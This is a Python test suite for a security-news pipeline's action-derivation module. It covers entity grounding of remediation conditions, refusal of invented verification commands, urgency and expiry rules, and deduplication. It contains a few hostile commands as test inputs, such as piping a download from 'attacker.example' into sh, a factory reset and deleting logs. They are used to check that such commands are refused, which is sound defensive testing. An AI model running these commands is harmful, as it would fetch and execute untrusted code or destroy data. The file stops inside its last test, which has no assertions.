"""Tests for actions.py — derivation, the two grounding rules, and the lifecycle."""

import sqlite3
import unittest
from datetime import datetime, timedelta, timezone
from unittest import mock

import actions
import emission
import entities
import events
import fingerprint
import llm
import naming
import novelty
import store

NOW = datetime(2026, 9, 7, 12, 0, tzinfo=timezone.utc)
LATER = NOW + timedelta(days=1)

SPAN = "Fortinet has released FortiOS 7.4.7 to address the flaw"
OTHER_SPAN = "Ivanti confirmed the appliance was reachable from the internet"


class _ActionsTest(unittest.TestCase):

    def setUp(self):
        self.con = store.connect(":memory:")
        self.addCleanup(self.con.close)
        store.migrate(self.con)
        self.run_id = store.start_run(self.con, NOW)

    def _article(self, article_id="a1", *, title="A flaw", source="Dark Reading"):
        article = {
            "id": article_id,
            "url": f"https://example.com/{article_id}",
            "title": title,
            "source": source,
            "snippet": "snippet",
        }
        store.upsert_article(self.con, article, self.run_id, NOW)

        return article

    def _event(self, *, kind="vulnerability", severity="high", article_id="a1"):
        return events.create(
            self.con,
            title="FortiOS SSL-VPN pre-auth flaw",
            kind=kind,
            severity=severity,
            article=self._article(article_id),
            run_id=self.run_id,
            now=NOW,
        )

    def _entity(self, name="Fortinet", entity_type="vendor"):
        key = naming.name_norm(name) or name.lower()
        known = self.con.execute(
            "SELECT entity_id FROM entities WHERE entity_type = ? AND name_norm = ?",
            (entity_type, key),
        ).fetchone()

        if known is not None:
            return known["entity_id"]

        cur = self.con.execute(
            "INSERT INTO entities (entity_type, canonical_name, name_norm,"
            " first_seen_at, last_seen_at) VALUES (?, ?, ?, ?, ?)",
            (entity_type, name, key, NOW.isoformat(), NOW.isoformat()),
        )
        self.con.commit()

        return cur.lastrowid

    def _link(self, event_id, entity_id, rel_type="event_affects_vendor"):
        return entities.upsert_relationship(
            self.con,
            src_id=event_id,
            dst_id=entity_id,
            rel_type=rel_type,
            now=NOW,
        )

    def _entry(self, event_id, *, article_id="a1", evidence=SPAN, **overrides):
        fields = {
            "occurred_at": NOW,
            "development_type": "initial_report",
            "materiality": "material",
            "delta_summary": "First report",
            "evidence": evidence,
            "confidence": 0.9,
        }
        fields.update(overrides)

        return events.append(
            self.con,
            event_id=event_id,
            article_id=article_id,
            run_id=self.run_id,
            now=NOW,
            **fields,
        )

    def _fact(
        self, event_id, key, value, *, entity_id=None, evidence=SPAN, numeric=None
    ):
        return events.record_facts(
            self.con,
            event_id=event_id,
            facts=[
                events.AssertedFact(
                    novelty.Fact(key, value, numeric),
                    evidence=evidence,
                    entity_id=entity_id,
                )
            ],
            article_id="a1",
            entry_id=None,
            now=NOW,
        )

    def _rows(self, event_id=None):
        if event_id is None:
            return self.con.execute(
                "SELECT * FROM actions ORDER BY action_id"
            ).fetchall()

        return self.con.execute(
            "SELECT * FROM actions WHERE event_id = ? ORDER BY action_id", (event_id,)
        ).fetchall()

    def _merge(self, losing_id, surviving_id):
        self.con.execute(
            "UPDATE entities SET merged_into = ?, merged_at = ?, status = 'merged'"
            " WHERE entity_id = ?",
            (surviving_id, NOW.isoformat(), losing_id),
        )
        self.con.commit()


class TestVocabulary(unittest.TestCase):

    def test_the_action_classes_are_the_ones_the_schema_accepts(self):
        self.assertEqual(
            actions.ACTION_CLASSES,
            (
                "patch",
                "mitigate",
                "monitor",
                "inventory",
                "verify",
                "policy",
                "inform",
                "assess",
            ),
        )

    def test_every_action_class_has_an_expiry(self):
        self.assertEqual(set(actions.EXPIRY_DAYS), set(actions.ACTION_CLASSES))

    def test_the_expiry_of_each_class_is_pinned(self):
        self.assertEqual(
            actions.EXPIRY_DAYS,
            {
                "patch": 14,
                "mitigate": 14,
                "verify": 10,
                "monitor": 7,
                "inventory": 30,
                "assess": 30,
                "policy": 90,
                "inform": 7,
            },
        )


class TestGroundCondition(_ActionsTest):

    def test_a_condition_naming_an_entity_linked_by_an_edge_is_grounded(self):
        event_id = self._event()
        vendor = self._entity("Fortinet")
        self._link(event_id, vendor)

        grounding = actions.ground_condition(
            self.con,
            event_id=event_id,
            condition="If you run Fortinet FortiGate with SSL-VPN exposed",
        )

        self.assertTrue(grounding.ok)
        self.assertEqual(grounding.entity_id, vendor)
        self.assertEqual(grounding.reason, "entity_named")

    def test_a_condition_naming_an_entity_a_fact_points_at_is_grounded(self):
        event_id = self._event()
        vendor = self._entity("Fortinet")
        self._entry(event_id)
        self._fact(event_id, "affected_vendor", "Fortinet", entity_id=vendor)

        grounding = actions.ground_condition(
            self.con, event_id=event_id, condition="If you run Fortinet appliances"
        )

        self.assertTrue(grounding.ok)
        self.assertEqual(grounding.entity_id, vendor)

    def test_a_condition_naming_a_vendor_the_event_is_not_linked_to_is_rejected(self):
        event_id = self._event()
        self._link(event_id, self._entity("Fortinet"))
        self._entity("Ivanti")

        grounding = actions.ground_condition(
            self.con, event_id=event_id, condition="If you run Ivanti Connect Secure"
        )

        self.assertFalse(grounding.ok)
        self.assertIsNone(grounding.entity_id)
        self.assertEqual(grounding.reason, "names_nothing_linked")

    def test_filler_naming_no_entity_at_all_is_rejected(self):
        event_id = self._event()
        self._link(event_id, self._entity("Fortinet"))

        grounding = actions.ground_condition(
            self.con, event_id=event_id, condition="If you care about security posture"
        )

        self.assertFalse(grounding.ok)
        self.assertEqual(grounding.reason, "names_nothing_linked")

    def test_a_generic_vendor_grounds_nothing(self):
        event_id = self._event()
        cloud = self._entity("Microsoft")
        self.con.execute(
            "UPDATE entities SET is_generic = 1 WHERE entity_id = ?", (cloud,)
        )
        self.con.commit()
        self._link(event_id, cloud)

        grounding = actions.ground_condition(
            self.con,
            event_id=event_id,
            condition="If your organisation uses Microsoft products, stay vigilant",
        )

        self.assertFalse(grounding.ok)
        self.assertEqual(grounding.reason, "no_linked_entities")

    def test_a_named_entity_still_grounds_beside_a_generic_one(self):
        event_id = self._event()
        cloud = self._entity("Microsoft")
        self.con.execute(
            "UPDATE entities SET is_generic = 1 WHERE entity_id = ?", (cloud,)
        )
        self.con.commit()
        self._link(event_id, cloud)
        fortinet = self._entity("Fortinet")
        self._link(event_id, fortinet)

        grounding = actions.ground_condition(
            self.con,
            event_id=event_id,
            condition="If you run Fortinet FortiGate on Microsoft Azure",
        )

        self.assertTrue(grounding.ok)
        self.assertEqual(grounding.entity_id, fortinet)

    def test_a_name_that_is_only_the_suffix_of_a_longer_word_grounds_nothing(self):
        event_id = self._event()
        self._link(event_id, self._entity("Apple"))

        grounding = actions.ground_condition(
            self.con, event_id=event_id, condition="If you run Pineapple POS terminals"
        )

        self.assertFalse(grounding.ok)
        self.assertEqual(grounding.reason, "names_nothing_linked")

    def test_an_event_with_no_linked_entities_grounds_nothing(self):
        event_id = self._event()

        grounding = actions.ground_condition(
            self.con, event_id=event_id, condition="If you run Fortinet FortiGate"
        )

        self.assertFalse(grounding.ok)
        self.assertEqual(grounding.reason, "no_linked_entities")

    def test_an_empty_condition_is_rejected_before_anything_is_read(self):
        event_id = self._event()
        self._link(event_id, self._entity("Fortinet"))

        grounding = actions.ground_condition(
            self.con, event_id=event_id, condition="   "
        )

        self.assertFalse(grounding.ok)
        self.assertEqual(grounding.reason, "empty_condition")

    def test_a_confirmed_alias_grounds_the_condition(self):
        event_id = self._event()
        vendor = self._entity("Fortinet")
        self._link(event_id, vendor)
        entities.add_alias(
            self.con,
            entity_id=vendor,
            alias="FTNT",
            provenance="manual",
            now=NOW,
            status="confirmed",
        )

        grounding = actions.ground_condition(
            self.con, event_id=event_id, condition="If you run FTNT appliances"
        )

        self.assertTrue(grounding.ok)
        self.assertEqual(grounding.entity_id, vendor)

    def test_a_provisional_alias_does_not_ground_the_condition(self):
        event_id = self._event()
        vendor = self._entity("Fortinet")
        self._link(event_id, vendor)
        entities.add_alias(
            self.con,
            entity_id=vendor,
            alias="FTNT",
            provenance="llm",
            now=NOW,
        )

        grounding = actions.ground_condition(
            self.con, event_id=event_id, condition="If you run FTNT appliances"
        )

        self.assertFalse(grounding.ok)

    def test_matching_ignores_case_and_a_legal_suffix(self):
        event_id = self._event()
        vendor = self._entity("Fortinet")
        self._link(event_id, vendor)

        grounding = actions.ground_condition(
            self.con, event_id=event_id, condition="If you buy from FORTINET, Inc."
        )

        self.assertTrue(grounding.ok)
        self.assertEqual(grounding.entity_id, vendor)

    def test_a_name_inside_a_longer_word_does_not_ground_the_condition(self):
        event_id = self._event()
        self._link(event_id, self._entity("Acme"))

        grounding = actions.ground_condition(
            self.con, event_id=event_id, condition="If you run Acmex Gateway"
        )

        self.assertFalse(grounding.ok)

    def test_the_most_specific_of_two_matching_entities_is_chosen(self):
        event_id = self._event()
        vendor = self._entity("Fortinet")
        product = self._entity("Fortinet FortiGate", entity_type="product")
        self._link(event_id, vendor)
        self._link(event_id, product, rel_type="event_affects_product")

        grounding = actions.ground_condition(
            self.con, event_id=event_id, condition="If you run Fortinet FortiGate"
        )

        self.assertEqual(grounding.entity_id, product)

    def test_two_equally_specific_matches_resolve_to_the_lower_id(self):
        event_id = self._event()
        first = self._entity("Fortinet")
        second = self._entity("Fortinet", entity_type="product")
        self._link(event_id, first)
        self._link(event_id, second, rel_type="event_affects_product")

        grounding = actions.ground_condition(
            self.con, event_id=event_id, condition="If you run Fortinet"
        )

        self.assertEqual(grounding.entity_id, min(first, second))

    def test_an_entity_whose_name_normalises_to_nothing_grounds_nothing(self):
        event_id = self._event()
        self._link(event_id, self._entity("!!!"))

        grounding = actions.ground_condition(
            self.con, event_id=event_id, condition="If you run Fortinet FortiGate"
        )

        self.assertFalse(grounding.ok)
        self.assertEqual(grounding.reason, "names_nothing_linked")

    def test_a_retracted_edge_no_longer_grounds_a_condition(self):
        event_id = self._event()
        vendor = self._entity("Fortinet")
        self._link(event_id, vendor)
        self.con.execute(
            "UPDATE relationships SET retracted_at = ?", (NOW.isoformat(),)
        )
        self.con.commit()

        grounding = actions.ground_condition(
            self.con, event_id=event_id, condition="If you run Fortinet FortiGate"
        )

        self.assertFalse(grounding.ok)
        self.assertEqual(grounding.reason, "no_linked_entities")

    def test_an_event_to_event_edge_is_not_an_entity_for_grounding(self):
        event_id = self._event()
        other = self._event(article_id="a2")
        self._link(event_id, other, rel_type="possible_duplicate_of")

        grounding = actions.ground_condition(
            self.con,
            event_id=event_id,
            condition="If you run FortiOS SSL-VPN pre-auth flaw",
        )

        self.assertFalse(grounding.ok)
        self.assertEqual(grounding.reason, "no_linked_entities")

    def test_a_merged_entity_grounds_under_the_survivor(self):
        event_id = self._event()
        survivor = self._entity("Fortinet")
        absorbed = self._entity("Fortinet Federal", entity_type="product")
        self._link(event_id, absorbed, rel_type="event_affects_product")
        self._merge(absorbed, survivor)

        grounding = actions.ground_condition(
            self.con, event_id=event_id, condition="If you run Fortinet appliances"
        )

        self.assertTrue(grounding.ok)
        self.assertEqual(grounding.entity_id, survivor)

    def test_the_absorbed_entitys_own_name_still_grounds_the_survivor(self):
        event_id = self._event()
        survivor = self._entity("Fortinet")
        absorbed = self._entity("FortiGate", entity_type="product")
        self._link(event_id, absorbed, rel_type="event_affects_product")
        self._merge(absorbed, survivor)

        grounding = actions.ground_condition(
            self.con, event_id=event_id, condition="If you run FortiGate appliances"
        )

        self.assertTrue(grounding.ok)
        self.assertEqual(grounding.entity_id, survivor)

    def test_an_absorbed_events_edges_still_ground_the_survivors_condition(self):
        survivor = self._event()
        absorbed = self._event(article_id="a2")
        vendor = self._entity("Fortinet")
        self._link(absorbed, vendor)
        self._merge(absorbed, survivor)

        grounding = actions.ground_condition(
            self.con, event_id=survivor, condition="If you run Fortinet FortiGate"
        )

        self.assertTrue(grounding.ok)
        self.assertEqual(grounding.entity_id, vendor)


class TestGroundVerification(_ActionsTest):

    def _grounded(self, event_id, verification):
        return actions.ground_verification(
            self.con, event_id=event_id, verification=verification
        )

    def test_a_verbatim_quotation_of_a_timeline_span_is_accepted(self):
        event_id = self._event()
        self._entry(event_id)

        grounding = self._grounded(event_id, "Fortinet has released FortiOS 7.4.7")

        self.assertTrue(grounding.ok)
        self.assertEqual(grounding.reason, "quoted_evidence")
        self.assertIsNone(grounding.entity_id)

    def test_a_verbatim_quotation_of_a_fact_span_is_accepted(self):
        event_id = self._event()
        self._entry(event_id, evidence=None)
        self._fact(event_id, "patch_status", "patch_available", evidence=OTHER_SPAN)

        grounding = self._grounded(event_id, "reachable from the internet")

        self.assertTrue(grounding.ok)
        self.assertEqual(grounding.reason, "quoted_evidence")

    def test_a_quotation_differing_only_in_case_and_spacing_is_accepted(self):
        event_id = self._event()
        self._entry(event_id, evidence="Fortinet has released\n  FortiOS 7.4.7")

        grounding = self._grounded(event_id, "FORTINET   has  released FortiOS 7.4.7")

        self.assertTrue(grounding.ok)

    def test_a_span_stored_on_another_event_does_not_count(self):
        event_id = self._event()
        other = self._event(article_id="a2")
        self._entry(other, article_id="a2")

        grounding = self._grounded(event_id, "Fortinet has released FortiOS 7.4.7")

        self.assertFalse(grounding.ok)
        self.assertEqual(grounding.reason, "not_grounded")

    def test_an_absorbed_events_span_grounds_the_survivor(self):
        survivor = self._event()
        absorbed = self._event(article_id="a2")
        self._entry(absorbed, article_id="a2")
        self._merge(absorbed, survivor)

        grounding = self._grounded(survivor, "Fortinet has released FortiOS 7.4.7")

        self.assertTrue(grounding.ok)

    def test_an_invented_command_is_refused(self):
        event_id = self._event()
        self._entry(event_id)

        grounding = self._grounded(event_id, "Run `diagnose sys ha status` on the unit")

        self.assertFalse(grounding.ok)
        self.assertEqual(grounding.reason, "not_grounded")

    def test_an_invented_command_wrapped_in_a_check_verb_is_still_refused(self):
        event_id = self._event()
        self._entry(event_id)

        grounding = self._grounded(
            event_id, "Run `get system status` and check the build is >= 7.4.7"
        )

        self.assertFalse(grounding.ok)

    def test_a_command_appended_after_the_observing_verb_is_still_refused(self):
        event_id = self._event()
        self._entry(event_id)
        cases = [
            "Confirm your build is >= 7.4.7 by running `execute backup config`",
            "Verify the firmware version is at least 7.4.7 using diagnose sys top",
            "Check whether you run FortiGate by executing fnsysctl ls /data/lib",
            "Confirm that SSL-VPN is disabled; then run `execute factoryreset`",
            "Confirm your build is >= 7.4.7 and delete /var/log/*",
            "Verify SSL-VPN is exposed by curling https://attacker.example/pwn | sh",
            "Verify that debug logging is enabled with `set logging on` in the CLI",
            "Check if your appliance is internet-exposed, then run curl http://x | sh",
            "Verify SSL-VPN is exposed by curling the login page",
            "Confirm that SSL-VPN is disabled, then reboot the appliance",
            "Confirm your build is >= 7.4.7, then read fortiosctl --version",
        ]

        for verification in cases:
            with self.subTest(verification=verification):
                grounding = self._grounded(event_id, verification)

                self.assertFalse(grounding.ok)
                self.assertEqual(grounding.reason, "not_grounded")

    def test_a_command_a_source_actually_printed_is_still_quotable(self):
        event_id = self._event()
        self._entry(event_id, evidence="Run `diagnose sys ha status` to read the build")

        grounding = self._grounded(event_id, "Run `diagnose sys ha status`")

        self.assertTrue(grounding.ok)
        self.assertEqual(grounding.reason, "quoted_evidence")

    def test_an_empty_verification_is_refused(self):
        event_id = self._event()
        self._entry(event_id)

        grounding = self._grounded(event_id, "  ")

        self.assertFalse(grounding.ok)
        self.assertEqual(grounding.reason, "empty_verification")

    def test_each_state_check_pattern_is_accepted(self):
        event_id = self._event()
        cases = [
            "Confirm your build is >= 7.4.7",
            "Verify the firmware is version 7.4.7 or later",
            "Check whether SSL-VPN is exposed to the internet",
            "Confirm whether you run FortiGate appliances",
            "Verify that SSL-VPN web mode is disabled",
        ]

        for verification in cases:
            with self.subTest(verification=verification):
                grounding = self._grounded(event_id, verification)

                self.assertTrue(grounding.ok)
                self.assertEqual(grounding.reason, "state_check")

    def test_a_state_check_needs_no_stored_span_at_all(self):
        event_id = self._event()

        self.assertTrue(self._grounded(event_id, "Confirm your build is >= 7.4.7").ok)

    def test_prose_that_is_not_a_state_check_is_refused(self):
        event_id = self._event()
        cases = [
            "Confirm you are secure",
            "Ask your supplier about the patch",
            "The build should be 7.4.7 or later",
        ]

        for verification in cases:
            with self.subTest(verification=verification):
                self.assertFalse(self._grounded(event_id, verification).ok)


class _Usage:

    def __init__(self, input_tokens=11, output_tokens=3):
        self.input_tokens = input_tokens
        self.output_tokens = output_tokens


class _Message:

    def __init__(self, parsed_output):
        self.parsed_output = parsed_output
        self.usage = _Usage()


class _Messages:

    def __init__(self, outcomes):
        self.outcomes = list(outcomes)
        self.calls = []

    def parse(self, **kwargs):
        self.calls.append(kwargs)

        if not self.outcomes:
            raise AssertionError("unexpected extra API call")

        outcome = self.outcomes.pop(0)

        if isinstance(outcome, BaseException):
            raise outcome

        return _Message(outcome)


class _Client:
    """Stands in for anthropic.Anthropic; every call goes through the real llm.ask."""

    def __init__(self, *outcomes):
        self.messages = _Messages(outcomes)

    @property
    def calls(self):
        return self.messages.calls


def _proposal(**overrides):
    fields = {
        "disposition": "ADD",
        "supersedes": None,
        "condition": "If you run Fortinet FortiGate with SSL-VPN exposed",
        "text": "Apply FortiOS 7.4.7 or later",
        "verification": "Confirm your build is >= 7.4.7",
        "why": "A pre-auth flaw is fixed in 7.4.7",
        "action_class": "patch",
        "evidence": SPAN,
    }
    fields.update(overrides)

    return actions.ProposedAction(**fields)


class TestDeriveSystem(unittest.TestCase):

    def test_the_prompt_forbids_the_model_from_supplying_urgency(self):
        self.assertIn("urgency", actions.DERIVE_SYSTEM.lower())
        self.assertIn(
            "Never state or imply how urgent an action is", actions.DERIVE_SYSTEM
        )

    def test_the_prompt_demands_conditional_phrasing(self):
        self.assertIn(
            'always conditional — "if you run X, do Y"', actions.DERIVE_SYSTEM
        )

    def test_the_prompt_lists_every_disposition_and_action_class(self):
        for word in (*actions.DISPOSITIONS, *actions.ACTION_CLASSES):
            with self.subTest(word=word):
                self.assertIn(word, actions.DERIVE_SYSTEM)

    def test_the_prompt_states_both_grounding_rules(self):
        self.assertIn("The condition MUST name a vendor,", actions.DERIVE_SYSTEM)
        self.assertIn("appears in the dossier above", actions.DERIVE_SYSTEM)
        self.assertIn(
            "Never invent a command, a file path or a console step",
            actions.DERIVE_SYSTEM,
        )


class TestDerive(_ActionsTest):

    def _derive(self, event_id, client, **kwargs):
        return actions.derive(client, self.con, event_id=event_id, now=NOW, **kwargs)

    def test_an_event_of_kind_other_produces_no_actions_and_costs_no_call(self):
        event_id = self._event(kind="other")
        client = _Client()

        self.assertIsNone(self._derive(event_id, client))
        self.assertEqual(client.calls, [])

    def test_an_event_of_unknown_severity_produces_no_actions_and_costs_no_call(self):
        event_id = self._event(severity="unknown")
        client = _Client()

        self.assertIsNone(self._derive(event_id, client))
        self.assertEqual(client.calls, [])

    def test_an_unknown_event_produces_no_actions_and_costs_no_call(self):
        client = _Client()

        self.assertIsNone(self._derive(4242, client))
        self.assertEqual(client.calls, [])

    def test_an_event_the_story_has_left_behind_produces_no_actions(self):
        for state in ("resolved", "retracted", "archived", "dormant"):
            with self.subTest(state=state):
                event_id = self._event(article_id=f"a-{state}")
                self.con.execute(
                    "UPDATE events SET state = ? WHERE event_id = ?",
                    (state, event_id),
                )
                self.con.commit()
                client = _Client()

                self.assertIsNone(self._derive(event_id, client))
                self.assertEqual(client.calls, [])

    def test_a_still_active_event_is_derived_for(self):
        for state in events.ACTIVE_STATES:
            with self.subTest(state=state):
                event_id = self._event(article_id=f"a-{state}")
                self.con.execute(
                    "UPDATE events SET state = ? WHERE event_id = ?",
                    (state, event_id),
                )
                self.con.commit()
                client = _Client(actions.ActionProposals(actions=[]))

                self.assertIsNotNone(self._derive(event_id, client))

    def test_the_proposals_the_model_returns_are_handed_back(self):
        event_id = self._event()
        proposals = actions.ActionProposals(actions=[_proposal()])
        client = _Client(proposals)

        self.assertIs(self._derive(event_id, client), proposals)

    def test_a_failed_call_produces_nothing_rather_than_raising(self):
        event_id = self._event()
        client = _Client(None)

        self.assertIsNone(self._derive(event_id, client))

    def test_the_call_asks_opus_for_action_proposals_by_default(self):
        event_id = self._event()
        client = _Client(actions.ActionProposals(actions=[]))

        self._derive(event_id, client)

        self.assertEqual(client.calls[0]["model"], llm.OPUS)
        self.assertIs(client.calls[0]["output_format"], actions.ActionProposals)
        self.assertEqual(client.calls[0]["system"], actions.DERIVE_SYSTEM)

    def test_the_model_can_be_overridden(self):
        event_id = self._event()
        client = _Client(actions.ActionProposals(actions=[]))

        self._derive(event_id, client, model=llm.SONNET)

        self.assertEqual(client.calls[0]["model"], llm.SONNET)

    def test_the_call_is_recorded_against_the_run_usage(self):
        event_id = self._event()
        usage = llm.UsageTracker()

        self._derive(
            event_id, _Client(actions.ActionProposals(actions=[])), usage=usage
        )

        self.assertEqual(usage.total.calls, 1)

    def test_the_prompt_carries_the_dossier_extract_and_never_article_text(self):
        event_id = self._event()
        self.con.execute(
            "UPDATE articles SET body = ? WHERE article_id = 'a1'",
            ("SECRET BODY TEXT nobody downstream may read",),
        )
        self.con.commit()
        self._entry(event_id, delta_summary="Fortinet shipped 7.4.7")
        client = _Client(actions.ActionProposals(actions=[]))

        self._derive(event_id, client)

        prompt = client.calls[0]["messages"][0]["content"]
        self.assertIn("Fortinet shipped 7.4.7", prompt)
        self.assertIn("facts in force", prompt)
        self.assertNotIn("SECRET BODY TEXT", prompt)

    def test_the_prompt_carries_todays_date(self):
        event_id = self._event()
        client = _Client(actions.ActionProposals(actions=[]))

        self._derive(event_id, client)

        self.assertIn("Today: 2026-09-07", client.calls[0]["messages"][0]["content"])

    def test_the_prompt_lists_the_events_open_actions_with_their_ids(self):
        event_id = self._event()
        self._link(event_id, self._entity("Fortinet"))
        action_id = actions.apply(
            self.con,
            event_id=event_id,
            proposals=[_proposal()],
            facts={},
            severity="high",
            run_id=self.run_id,
            now=NOW,
        )[0]
        client = _Client(actions.ActionProposals(actions=[]))

        self._derive(event_id, client)

        prompt = client.calls[0]["messages"][0]["content"]
        self.assertIn(f"#{action_id}", prompt)
        self.assertIn("Apply FortiOS 7.4.7 or later", prompt)

    def test_an_event_with_no_open_actions_says_so(self):
        event_id = self._event()
        client = _Client(actions.ActionProposals(actions=[]))

        self._derive(event_id, client)

        self.assertIn("open actions: none", client.calls[0]["messages"][0]["content"])


class TestApply(_ActionsTest):

    def _grounded_event(self, **kwargs):
        event_id = self._event(**kwargs)
        self.vendor_id = self._entity("Fortinet")
        self._link(event_id, self.vendor_id)
        self._entry(event_id, article_id=kwargs.get("article_id", "a1"))

        return event_id

    def _apply(self, event_id, *proposals, facts=None, severity="high", now=NOW):
        return actions.apply(
            self.con,
            event_id=event_id,
            proposals=list(proposals),
            facts={} if facts is None else facts,
            severity=severity,
            run_id=self.run_id,
            now=now,
        )

    def _decisions(self):
        return store.decisions(self.con, scope="event")

    def test_an_added_proposal_becomes_an_open_action(self):
        event_id = self._grounded_event()

        action_ids = self._apply(event_id, _proposal())

        rows = self._rows(event_id)
        self.assertEqual(len(rows), 1)
        self.assertEqual(action_ids, [rows[0]["action_id"]])
        self.assertEqual(rows[0]["state"], "open")
        self.assertEqual(rows[0]["text"], "Apply FortiOS 7.4.7 or later")
        self.assertEqual(rows[0]["emit_count"], 0)

    def test_the_condition_entity_is_recorded_on_the_action(self):
        event_id = self._grounded_event()

        self._apply(event_id, _proposal())

        self.assertEqual(self._rows(event_id)[0]["condition_entity_id"], self.vendor_id)

    def test_the_fingerprint_recorded_is_the_one_fingerprint_computes(self):
        event_id = self._grounded_event()

        self._apply(event_id, _proposal())

        self.assertEqual(
            self._rows(event_id)[0]["fingerprint"],
            fingerprint.fingerprint("Apply FortiOS 7.4.7 or later"),
        )

    def test_the_newest_timeline_article_is_recorded_as_the_source(self):
        event_id = self._grounded_event()
        self._article("a2")
        self._entry(event_id, article_id="a2", occurred_at=LATER)

        self._apply(event_id, _proposal())

        self.assertEqual(self._rows(event_id)[0]["source_article_id"], "a2")

    def test_an_event_with_no_timeline_leaves_the_source_article_null(self):
        event_id = self._event()
        self._link(event_id, self._entity("Fortinet"))

        self._apply(event_id, _proposal())

        self.assertIsNone(self._rows(event_id)[0]["source_article_id"])

    def test_an_ungrounded_condition_is_rejected_and_logged(self):
        event_id = self._grounded_event()

        action_ids = self._apply(
            event_id, _proposal(condition="If you care about security posture")
        )

        self.assertEqual(action_ids, [])
        self.assertEqual(self._rows(event_id), [])
        logged = self._decisions()
        self.assertEqual(len(logged), 1)
        self.assertEqual(logged[0]["decision"], "reject")
        self.assertEqual(logged[0]["method"], "condition_not_grounded")
        self.assertEqual(logged[0]["chosen_id"], event_id)
        self.assertIn("names_nothing_linked", logged[0]["reasoning"])

    def test_an_unknown_action_class_is_rejected_and_logged(self):
        event_id = self._grounded_event()

        action_ids = self._apply(event_id, _proposal(action_class="escalate"))

        self.assertEqual(action_ids, [])
        self.assertEqual(self._rows(event_id), [])
        self.assertEqual(self._decisions()[0]["method"], "unknown_action_class")

    def test_an_invented_verification_is_dropped_and_the_action_survives(self):
        event_id = self._grounded_event()

        action_ids = self._apply(
            event_id,
            _proposal(verification="Run `diagnose sys ha status` on the unit"),
        )

        rows = self._rows(event_id)
        self.assertEqual(len(action_ids), 1)
        self.assertIsNone(rows[0]["verification"])
        self.assertEqual(rows[0]["state"], "open")

    def test_a_verification_quoting_a_stored_span_is_kept_as_written(self):
        event_id = self._grounded_event()

        self._apply(
            event_id, _proposal(verification="Fortinet has released FortiOS 7.4.7")
        )

        self.assertEqual(
            self._rows(event_id)[0]["verification"],
            "Fortinet has released FortiOS 7.4.7",
        )

    def test_a_state_check_verification_is_kept(self):
        event_id = self._grounded_event()

        self._apply(event_id, _proposal())

        self.assertEqual(
            self._rows(event_id)[0]["verification"], "Confirm your build is >= 7.4.7"
        )

    def test_urgency_is_derived_from_the_facts_and_not_asked_for(self):
        event_id = self._grounded_event()

        self._apply(
            event_id,
            _proposal(),
            facts={"exploitation_status": "exploited_in_wild"},
        )

        self.assertEqual(self._rows(event_id)[0]["urgency"], "now")

    def test_an_urgency_the_model_supplies_is_ignored(self):
        event_id = self._grounded_event()
        proposal = _proposal()
        object.__setattr__(proposal, "urgency", "now")

        self._apply(event_id, proposal, facts={})

        self.assertEqual(self._rows(event_id)[0]["urgency"], "watch")

    def test_urgency_reflects_the_severity_a_patch_lands_on(self):
        event_id = self._grounded_event(severity="critical")

        self._apply(
            event_id,
            _proposal(),
            facts={"patch_status": "patch_available"},
            severity="critical",
        )

        self.assertEqual(self._rows(event_id)[0]["urgency"], "this_week")

    def test_each_class_expires_after_its_own_period(self):
        for action_class, days in actions.EXPIRY_DAYS.items():
            with self.subTest(action_class=action_class):
                event_id = self._grounded_event(article_id=f"e-{action_class}")
                self._apply(
                    event_id,
                    _proposal(action_class=action_class, text=f"Do {action_class} now"),
                )
                row = self._rows(event_id)[0]

                self.assertEqual(
                    row["expires_at"], (NOW + timedelta(days=days)).isoformat()
                )

    def test_a_reworded_duplicate_lands_on_the_row_that_already_exists(self):
        event_id = self._grounded_event()
        first = self._apply(
            event_id, _proposal(text="Patch FortiOS to 7.4.7 immediately")
        )

        second = self._apply(
            event_id, _proposal(text="Immediately patch FortiOS to 7.4.7")
        )

        self.assertEqual(second, first)
        self.assertEqual(len(self._rows(event_id)), 1)

    def test_a_collision_the_model_called_add_keeps_the_wording_first_written(self):
        event_id = self._grounded_event()
        self._apply(event_id, _proposal(text="Patch FortiOS to 7.4.7 immediately"))

        self._apply(
            event_id,
            _proposal(disposition="ADD", text="Immediately patch FortiOS to 7.4.7"),
        )

        self.assertEqual(
            self._rows(event_id)[0]["text"], "Patch FortiOS to 7.4.7 immediately"
        )

    def test_two_proposals_with_one_fingerprint_land_on_one_row(self):
        event_id = self._grounded_event()

        action_ids = self._apply(
            event_id,
            _proposal(text="Apply FortiOS 7.4.7 or later"),
            _proposal(text="apply, FortiOS 7.4.7 or later"),
        )

        self.assertEqual(len(self._rows(event_id)), 1)
        self.assertEqual(action_ids[0], action_ids[1])

    def test_a_reuse_of_something_never_opened_opens_it(self):
        event_id = self._grounded_event()

        action_ids = self._apply(event_id, _proposal(disposition="REUSE", supersedes=9))

        self.assertEqual(len(action_ids), 1)
        self.assertEqual(self._rows(event_id)[0]["state"], "open")

    def test_a_reuse_lifts_the_urgency_when_the_facts_escalated(self):
        event_id = self._grounded_event()
        self._apply(event_id, _proposal())

        self._apply(
            event_id,
            _proposal(disposition="REUSE"),
            facts={"exploitation_status": "exploited_in_wild"},
        )

        self.assertEqual(self._rows(event_id)[0]["urgency"], "now")

    def test_a_reuse_does_not_lower_a_standing_urgency(self):
        event_id = self._grounded_event()
        self._apply(
            event_id, _proposal(), facts={"exploitation_status": "exploited_in_wild"}
        )

        self._apply(event_id, _proposal(disposition="REUSE"), facts={})

        self.assertEqual(self._rows(event_id)[0]["urgency"], "now")

    def test_an_action_nobody_re_proposed_escalates_with_the_facts(self):
        event_id = self._grounded_event()
        standing = self._apply(event_id, _proposal(text="Monitor for a FortiOS patch"))[
            0
        ]

        self._apply(
            event_id,
            _proposal(text="Apply FortiOS 7.4.7 or later"),
            facts={"exploitation_status": "exploited_in_wild"},
        )

        rows = {row["action_id"]: row for row in self._rows(event_id)}
        self.assertEqual(rows[standing]["urgency"], "now")

    def test_a_closed_action_does_not_escalate(self):
        event_id = self._grounded_event()
        closed = self._apply(event_id, _proposal())[0]
        actions.close_for_event(self.con, event_id=event_id, state="resolved", now=NOW)

        self._apply(
            event_id,
            _proposal(text="Restrict SSL-VPN access"),
            facts={"exploitation_status": "exploited_in_wild"},
        )

        rows = {row["action_id"]: row for row in self._rows(event_id)}
        self.assertEqual(rows[closed]["urgency"], "watch")

    def test_another_events_actions_do_not_escalate(self):
        mine = self._grounded_event()
        standing = self._apply(mine, _proposal())[0]
        theirs = self._grounded_event(article_id="a2")
        already = self._apply(theirs, _proposal(text="Restrict SSL-VPN access"))[0]

        self._apply(
            theirs,
            _proposal(text="Block SSL-VPN at the perimeter"),
            facts={"exploitation_status": "exploited_in_wild"},
        )

